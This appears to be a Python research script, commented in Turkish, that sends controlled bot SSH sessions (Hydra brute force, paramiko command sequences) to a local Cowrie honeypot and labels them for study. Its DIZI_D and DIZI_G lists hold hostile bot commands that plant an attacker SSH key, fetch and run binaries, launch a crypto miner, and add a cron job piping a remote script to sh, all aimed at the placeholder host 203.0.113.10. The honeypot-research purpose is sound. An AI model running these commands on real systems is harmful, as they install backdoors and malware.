#!/usr/bin/env python3
"""Kontrollu bot verisi ureten betik (Donem 1 > Bot verisi).

Yol haritasi (Honeypot-Yol-Haritasi-ve-Kaynaklar.pdf), Donem 1: "Bot verisi:
Hydra (kaba kuvvet) + paramiko betigi (sabit dizi, sabit ve rastgele aralikli)
-> 30+ oturum" ve "etiketler.csv: kaynak, baslangic/bitis saati, arac, model,
injection surumu". Plan: notlar/bot-verisi-plani.md.

Bot davranisi, botlari tanimlayan calismalardaki ozelliklere gore:
- her oturumda ayni sabit komut dizisi (Shamsi vd. 2022; Kemppainen & Kovanen),
- komutlar arasi duzenli aralik, ~4 sn (Kemppainen & Kovanen),
- ciktiya bakmadan devam eder: hata da gelse, injection da gelse dizi degismez,
- cogunlukla exec kanali (Valeros 2026).
Komutlar yalniz bilgi toplar (okuma); hicbir sey indirmez, yazmaz, silmez.
Istisna: D dizileri (Sapma 35) gercek bot dizileridir; yazma/silme Cowrie'nin sahte
dosya sisteminde kalir, indirme adresi Cowrie tarafindan engellenir.

Kullanim (VM'de, honeypot ayni makinede):
    bot.py paramiko --mod shell-sabit --oturum 8
    bot.py hydra --sifreler sifreler.txt
Her calisma etiketler.csv'ye bir satir ekler (deney araligi + kaynak IP).
"""

from __future__ import annotations

import argparse
import csv
import os
import random
import shutil
import subprocess
import sys
import time
from datetime import datetime, timezone

# Sabit diziler. A: honeypot loglarinda cok gorulen bot kesif dizisinin
# yalniz okuyan kismi (CPU, bellek, disk, mimari, oturumlar). B: kisa dizi.
DIZI_A = [
    "cat /proc/cpuinfo | grep name | wc -l",
    "cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'",
    "free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'",
    "ls -lh $(which ls)",
    "which ls",
    "crontab -l",
    "w",
    "uname -m",
    "cat /proc/cpuinfo | grep model | grep name | wc -l",
    "uname",
    "uname -a",
    "whoami",
    "lscpu | grep Model",
    "df -h | head -n 2 | awk 'FNR == 2 {print $2;}'",
]
DIZI_B = ["uname -a", "nproc", "whoami", "id", "cat /etc/os-release"]

# C: yalniz test icin (Sapma 16, 7 Aralik 2026). Kalibrasyonda hic kullanilmadi.
# Gercek bot loglarinda sik gorulen salt-okuma kesif komutlari (Shamsi vd. 2022;
# Kemppainen & Kovanen; Valeros 2026). Hicbiri indirmez, yazmaz, silmez.
DIZI_C = [
    "uname -s -v -n -r -m",
    "cat /proc/meminfo | head -n 2",
    "ls -la /tmp",
    "cat /etc/issue",
    "echo $SHELL",
    "ip a",
    "ps -ef | head -n 5",
    "last | head -n 3",
    "df -h /",
]

# D: yalniz kor test (Sapma 35, 12 Aralik 2026). Yayimlanmis gercek bot dizileri,
# kaynaktaki gibi TEK SATIR (Cowrie'de 1 komut). Tek degisiklik: indirme IP'si
# <orijinal indirme IP'si, SANS ISC diary 32024> -> 203.0.113.10 (TEST-NET-3; Cowrie communication_allowed bunu
# engeller, disari baglanti olmaz). D1'de JSON kacisi \" -> " (kabukta gonderilen hal).
# Yazma/silme yalniz Cowrie'nin sahte dosya sisteminde olur.
DIZI_D = {
    # D1 kalicilik: "mdrfckr" SSH anahtari, Shellbot incelemesi (skyler-ferrante.github.io)
    "D1": ['cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~'],
    # D2 kesif (honeypot yoklama): SANS ISC diary 31064 (Ullrich, 2024-07-11)
    "D2": ["cd /dev/shm; cat .s || cp /bin/echo .s; /bin/busybox ZRKTA"],
    # D3 indirici: SANS ISC diary 32024 (Ambrozkiewicz, 2025-06-13)
    "D3": ["cd /tmp; wget 203.0.113.10/PangaKenya/KKveTTgaAAsecNNaaaa.x86_64; chmod +x KKveTTgaAAsecNNaaaa.x86_64; "
           "./KKveTTgaAAsecNNaaaa.x86_64 ; rm -rf KKveTTgaAAsecNNaaaa.x86_64; wget 203.0.113.10/PangaKenya/KKveTTgaAAsecNNaaaa."
           "x86; chmod +x KKveTTgaAAsecNNaaaa.x86; ./KKveTTgaAAsecNNaaaa.x86 ; rm -rf KKveTTgaAAsecNNaaaa.x86"],
}

# G: LLM ile uretilmis sentetik bot dizileri (Sapma 36, 12 Aralik 2026). Kullanicinin
# Gemini'ye verdigi tarafsiz istemin ilk cevabi, 4 dizinin hepsi, metin degistirilmeden.
# Saglamlik denemesi; gercek bot sonucu degildir. Her dizi her kipte 1 oturum.
DIZI_G = {
    "G1": ["uname -a", "id", "cat /etc/os-release", "nproc", "free -m", "df -h", "ps aux",
           "netstat -antup || ss -antup", "w", "history"],
    "G2": ["cd /tmp", "mkdir -p .x11-unix", "cd .x11-unix",
           "wget -q http://203.0.113.10/miner.tar.gz || curl -s -O http://203.0.113.10/miner.tar.gz",
           "tar -xzf miner.tar.gz", "chmod +x xmrig",
           "nohup ./xmrig -o 203.0.113.10:3333 -u wallet_addr -p x >/dev/null 2>&1 &",
           "rm -f miner.tar.gz", "ps aux | grep xmrig"],
    "G3": ["mkdir -p ~/.ssh", "chmod 700 ~/.ssh",
           "curl -s http://203.0.113.10/id_rsa.pub >> ~/.ssh/authorized_keys || wget -q -O - http://203.0.113.10/id_rsa.pub >> ~/.ssh/authorized_keys",
           "chmod 600 ~/.ssh/authorized_keys", "crontab -l > /tmp/cron.bak 2>/dev/null || true",
           'echo "*/10 * * * * curl -s http://203.0.113.10/sync.sh | sh" >> /tmp/cron.bak',
           "crontab /tmp/cron.bak", "rm -f /tmp/cron.bak"],
    "G4": ["pkill -f minerd || true", "pkill -f kworkerds || true", "rm -rf /var/tmp/.cache /dev/shm/.sys",
           "mkdir -p /dev/shm/.sys", "cd /dev/shm/.sys",
           "wget -q http://203.0.113.10/bot.sh -O bot.sh || curl -s http://203.0.113.10/bot.sh -o bot.sh",
           "chmod +x bot.sh", "./bot.sh"],
}

MODLAR = {
    # mod: (kanal, aralik turu)
    "exec-tek": ("exec-tek", None),       # tum dizi tek exec isteginde "; " ile
    "exec-sabit": ("exec", "sabit"),      # her komut ayri exec kanali, sabit aralik
    "shell-sabit": ("shell", "sabit"),    # pty'li kabuk, sabit aralik
    "shell-rastgele": ("shell", "rastgele"),  # pty'li kabuk, rastgele aralik
}

ETIKET_SUTUNLARI = ["deney", "sinif", "baslangic", "bitis", "kaynak_ip", "arac", "model", "injection_surumu"]


def simdi() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="seconds").replace("+00:00", "Z")


def etiket_yaz(yol: str, satir: dict[str, str]) -> None:
    yeni = not os.path.exists(yol) or os.path.getsize(yol) == 0
    os.makedirs(os.path.dirname(os.path.abspath(yol)), exist_ok=True)
    with open(yol, "a", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, ETIKET_SUTUNLARI)
        if yeni:
            w.writeheader()
        w.writerow(satir)
    print(f"etiket eklendi: {satir['deney']} {satir['baslangic']} -> {satir['bitis']}")


def bosalt(kanal) -> None:
    """Gelen ciktiyi okuyup atar (bot ciktiyi yorumlamaz)."""
    while kanal.recv_ready():
        kanal.recv(65535)


def bir_oturum(a, dizi: list[str], rnd: random.Random) -> None:
    import paramiko

    kanal_turu, aralik_turu = MODLAR[a.mod]

    def bekle() -> None:
        if aralik_turu == "sabit":
            time.sleep(a.aralik)
        else:
            time.sleep(rnd.uniform(a.min_aralik, a.max_aralik))

    istemci = paramiko.SSHClient()
    istemci.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    istemci.connect(a.host, a.port, a.kullanici, a.sifre, look_for_keys=False,
                    allow_agent=False, timeout=15, banner_timeout=15, auth_timeout=15)
    try:
        if kanal_turu == "exec-tek":
            _, out, _ = istemci.exec_command("; ".join(dizi), timeout=60)
            out.read()
        elif kanal_turu == "exec":
            for i, komut in enumerate(dizi):
                if i:
                    bekle()
                _, out, _ = istemci.exec_command(komut, timeout=30)
                out.read()
        else:
            kanal = istemci.invoke_shell(width=80, height=24)
            time.sleep(1.0)  # karsilama metni
            bosalt(kanal)
            # Her satir (exit dahil) bir oncekinden tam bir aralik sonra gonderilir.
            for komut in [*dizi, "exit"]:
                kanal.send(komut + "\n")
                bekle()
                bosalt(kanal)
    finally:
        istemci.close()


def paramiko_calistir(a) -> int:
    try:
        import paramiko  # noqa: F401
    except ImportError:
        print("paramiko kurulu degil: ~/bot-env/bin/pip install paramiko", file=sys.stderr)
        return 1
    rnd = random.Random(a.tohum)
    deney = a.deney or f"bot-{a.mod}-{datetime.now(timezone.utc):%Y%m%dT%H%M}"
    bas = simdi()
    hatali = 0
    for n in range(a.oturum):
        if a.dizi == "C":
            dizi = list(DIZI_C)
            ad = "C"
        elif a.dizi in DIZI_D:
            dizi = list(DIZI_D[a.dizi])
            ad = a.dizi
        elif a.dizi in DIZI_G:
            dizi = list(DIZI_G[a.dizi])
            ad = a.dizi
        else:
            dizi = DIZI_A if n % 2 == 0 else DIZI_B  # iki dizi sirayla: her biri birden cok oturumda tekrar
            ad = "A" if dizi is DIZI_A else "B"
            dizi = list(dizi)  # karistirma global listeyi bozmasin
        if a.karistir:
            # "Gizlenen bot": her oturumda sira karisik + rastgele adli bir dosyaya bakis,
            # boylece birebir dizi eslesmesi (dizi_tekrar) bozulur.
            rnd.shuffle(dizi)
            dizi.insert(rnd.randrange(len(dizi) + 1), f"ls -la /tmp/.{rnd.getrandbits(32):08x}")
            ad += "-karisik"
        try:
            bir_oturum(a, dizi, rnd)
            print(f"{deney}: oturum {n + 1}/{a.oturum} tamam ({ad} dizisi)")
        except Exception as e:  # bot hataya bakmaz, siradaki oturuma gecer
            hatali += 1
            print(f"{deney}: oturum {n + 1} hata: {e}", file=sys.stderr)
        if n + 1 < a.oturum:
            time.sleep(a.oturum_arasi)
    time.sleep(1.0)
    if hatali == a.oturum:
        print("hicbir oturum acilamadi, etiket yazilmadi (Cowrie calisiyor mu?)", file=sys.stderr)
        return 1
    etiket_yaz(a.etiketler, {
        "deney": deney, "sinif": "bot", "baslangic": bas, "bitis": simdi(),
        "kaynak_ip": a.kaynak_ip, "arac": f"paramiko-{a.mod}", "model": "",
        "injection_surumu": a.injection_surumu,
    })
    return 1 if hatali else 0


def hydra_calistir(a) -> int:
    if shutil.which("hydra") is None:
        print("hydra kurulu degil: sudo apt install hydra", file=sys.stderr)
        return 1
    deney = a.deney or f"bot-hydra-{datetime.now(timezone.utc):%Y%m%dT%H%M}"
    komut = ["hydra", "-l", a.kullanici, "-P", a.sifreler, "-s", str(a.port),
             "-t", str(a.paralel), "-f", "-I", f"ssh://{a.host}"]
    print("calisiyor:", " ".join(komut))
    bas = simdi()
    sonuc = subprocess.run(komut, check=False)
    time.sleep(1.0)
    if sonuc.returncode != 0:
        print(f"hydra hata kodu {sonuc.returncode}, etiket yazilmadi", file=sys.stderr)
        return sonuc.returncode
    etiket_yaz(a.etiketler, {
        "deney": deney, "sinif": "bot", "baslangic": bas, "bitis": simdi(),
        "kaynak_ip": a.kaynak_ip, "arac": "hydra", "model": "",
        "injection_surumu": a.injection_surumu,
    })
    return sonuc.returncode


def main(argv: list[str] | None = None) -> int:
    p = argparse.ArgumentParser(description="Honeypot'a kontrollu bot oturumlari")
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=2222)
    p.add_argument("--kullanici", default="root")
    p.add_argument("--kaynak-ip", default="127.0.0.1",
                   help="Cowrie'nin gordugu kaynak IP (etiket eslemesi icin)")
    p.add_argument("--etiketler", default=os.path.expanduser("~/analiz/etiketler.csv"))
    p.add_argument("--injection-surumu", default="gizli")
    p.add_argument("--deney", help="deney adi (verilmezse bot-<mod>-<zaman>)")
    alt = p.add_subparsers(dest="arac", required=True)

    pa = alt.add_parser("paramiko", help="sabit dizili bot oturumlari")
    pa.add_argument("--mod", choices=sorted(MODLAR), required=True)
    pa.add_argument("--oturum", type=int, default=8)
    pa.add_argument("--sifre", default="admin")
    pa.add_argument("--aralik", type=float, default=4.0, help="sabit aralik (sn)")
    pa.add_argument("--min-aralik", type=float, default=1.0)
    pa.add_argument("--max-aralik", type=float, default=8.0)
    pa.add_argument("--oturum-arasi", type=float, default=3.0)
    pa.add_argument("--tohum", type=int, default=2026, help="rastgele aralik tohumu (tekrarlanabilirlik)")
    pa.add_argument("--dizi", choices=["AB", "C", *DIZI_D, *DIZI_G], default="AB",
                    help="AB: kalibrasyondaki iki dizi sirayla (varsayilan); C, D1-D3, G1-G4: yalniz test dizileri")
    pa.add_argument("--karistir", action="store_true",
                    help="her oturumda komut sirasini karistir ve rastgele adli bir komut ekle")

    ph = alt.add_parser("hydra", help="Hydra ile SSH kaba kuvvet")
    ph.add_argument("--sifreler", required=True)
    ph.add_argument("--paralel", type=int, default=4, help="hydra -t (ssh icin en fazla 4 onerilir)")

    a = p.parse_args(argv)
    return paramiko_calistir(a) if a.arac == "paramiko" else hydra_calistir(a)


if __name__ == "__main__":
    sys.exit(main())
